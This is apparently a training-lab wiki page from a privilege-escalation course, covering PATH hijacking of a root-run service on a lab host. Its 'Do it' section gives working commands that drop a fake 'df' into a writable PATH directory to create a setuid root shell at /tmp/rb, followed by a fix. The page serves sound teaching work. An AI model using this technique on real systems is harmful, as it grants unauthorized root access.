# C04 · Station D — service PATH · ★★☆☆

> [[Chapter-04-Overview]] · Previous: [[C04-Station-C-Sudo-Wrapper-PATH]] · Next: [[C04-Station-E-Etc-Environment]]
> Host: `target-path`

The unit file sets `PATH=/opt/svc/bin:/usr/bin:/bin`. The program calls `df`. Docker does not boot systemd. `/usr/local/sbin/rtr-unit-runner` reads that unit every 20 seconds and runs it as root.

## Spot it

```bash
cat /etc/systemd/system/rtr-disk.service
cat /opt/svc/disk-status.sh
ls -ld /opt/svc/bin
```

## Do it

```bash
cat > /opt/svc/bin/df << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb
chmod 6777 /tmp/rb
EOF
chmod +x /opt/svc/bin/df
```

Wait about 20 seconds, then `/tmp/rb -p`. `systemctl` will not start this unit. The runner is the clock.

## Why

The runner sets the unit `PATH` and runs the script as root. `df` is your file because `/opt/svc/bin` is searched first.

## Fix

Call `/usr/bin/df`. Do not put a writable directory on a service `PATH`.
